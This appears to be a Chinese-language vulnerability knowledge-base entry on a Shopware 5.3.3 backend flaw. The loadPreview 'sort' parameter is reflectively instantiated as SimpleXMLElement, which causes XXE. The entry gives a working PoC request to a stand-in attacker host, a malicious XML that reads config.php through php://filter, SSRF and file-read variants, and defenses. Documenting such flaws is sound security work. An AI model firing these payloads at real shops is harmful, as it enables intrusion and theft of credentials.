---
id: web-php-framework-shopware-productstream-sort-reflection-instantiation-xxe
title: Shopware 5.3.3 后台 loadPreview 的 sort 参数被 LogawareReflectionHelper 反序列化成“类名→命名参数”，ReflectionClass 实例化 SimpleXMLElement 触发 XXE
type: scenario
domain: web
path: web/php/framework
technique: shopware-productstream-sort-reflection-named-arguments-simplexml-xxe
tags:
- php
- shopware
- deserialization
- reflection
- simplexml
- xxe
- backend
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: Shopware 5.3.3
verification:
  verified_by: V1185
  verified_at: '2026-12-13T19:55:03+08:00'
  notes: 已对照原文与图片核对 Shopware 5.3.3 后台 sort 反射实例化链；PoC 结构按代码补全，XXE 未复现
url: /docs/web/php/framework/web-php-framework-shopware-productstream-sort-reflection-instantiation-xxe/
draft: false
kb_aliases:
- Shopware sort 反序列化
- ProductStream loadPreview XXE
- LogawareReflectionHelper unserialize
- createInstanceFromNamedArguments
- ReflectionClass newInstanceArgs XXE
---

## 一句话结论

Shopware 5.3.3 后台 `ProductStream/loadPreview` 把请求参数 `sort` 传给 `RepositoryInterface::unserialize()`，实际执行的是 `LogawareReflectionHelper::unserialize()`：它遍历「类名 => 构造参数数组」，用 `ReflectionClass` 的 `createInstanceFromNamedArguments()` 按参数名实例化任意类。构造 `sort={"SimpleXMLElement":{"data":"http://攻击者/xxe.xml","options":2,"data_is_url":1}}` 即可在服务端发起 XXE，读取本地文件或外带数据。

## 原理

- 入口：`engine/Shopware/Controllers/Backend/ProductStream.php` 的 `loadPreviewAction()` 取 `sort`，调用 `$streamRepo->unserialize($sorting)`，该方法由 `LogawareReflectionHelper` 实现。
- `LogawareReflectionHelper::unserialize($serialized)` 对每个 `$className => $arguments` 执行 `explode('|', $className)[0]` 取类名，然后 `$this->reflector->createInstanceFromNamedArguments($className, $arguments)`。
- `ReflectionHelper::createInstanceFromNamedArguments()` 用 `new ReflectionClass($className)`，读取构造函数参数名，从 `$arguments` 按名取值，最后 `newInstanceArgs($newParams)`——类名和每个构造参数值都由请求控制。
- 选 `SimpleXMLElement`：命名参数 `data`/`options`/`data_is_url` 对应 `__construct($data,$options,$dataIsURL)`，`data_is_url=1` 让 `data` 被当作 URL 加载，`options=2` 开启 `LIBXML_NOENT`，恶意 XML 中的外部实体即可读取/外带文件。
- 需要后台会话：接口在 `/backend/` 下，请求带 Shopware 后台 Cookie；原文环境为 5.3.3。

## 触发条件

- Shopware 5.3.3（原文版本）后台可访问、攻击者持有后台会话或能借 CSRF 触发。
- `sort` 参数未经结构白名单直接进入反射实例化。
- PHP 允许加载外部实体（旧版 libxml），且目标可访问攻击者 XML。

## 利用步骤

1. 在攻击者服务器放置 `xxe.xml`（外部实体指向 `php://filter` 或外带 DTD）。
2. 登录后台，构造 `sort` JSON：类名 `SimpleXMLElement`，参数 `data` 指向恶意 XML、`options=2`、`data_is_url=1`。
3. 请求 `loadPreview` 接口，观察响应与外带日志；文件内容可 Base64 回显/外带。
4. 换类名/参数可实例化其他内置类，形成 SSRF/文件读取。

## PoC

```http
GET /backend/ProductStream/loadPreview?sort=%7B%22SimpleXMLElement%22%3A%7B%22data%22%3A%22http%3A%2F%2Fattacker%2Fxxe.xml%22%2C%22options%22%3A2%2C%22data_is_url%22%3A1%7D%7D&conditions=%7B%7D&shopId=1&currencyId=1&customerGroupKey=EK&page=1&start=0&limit=25 HTTP/1.1
Host: target
Cookie: SHOPWARE...=<后台会话>
```

```xml
<!-- xxe.xml -->
<?xml version="1.0"?>
<!DOCTYPE x [<!ENTITY e SYSTEM "php://filter/read=convert.base64-encode/resource=config.php">]>
<x>&e;</x>
```

## 变体与关联

- 变体：类名换成其他有危险构造函数的内置类（`SoapClient` SSRF、`SplFileObject` 读文件）；JSON 键可用 `类名|任意后缀`，代码会 `explode('|')[0]` 截取。
- 关联：`class_exists` + `new $classname` 直接实例化内置类；`array_walk`/反序列化 POP 链中的 `new $key($value)`；`SimpleXMLElement` 原生类 XXE。
- 边界：后台权限、`sort` 结构校验、`libxml_disable_entity_loader(true)`、PHP 8 默认禁用外部实体都会阻断。

## 检测与防御

- 检测：后台请求 `sort` 中出现类名 `SimpleXMLElement`/`SoapClient` 或 `data_is_url` 字段；服务器向外请求陌生 XML；日志出现 `<!ENTITY`、`php://filter`。
- 防御：`sort` 只接受固定排序字段白名单（如 `Shopware\...\PriceSorting`），禁止任意类名；反射实例化前校验类名前缀；服务端禁用外部实体（PHP 8 / `libxml_disable_entity_loader(true)`）。
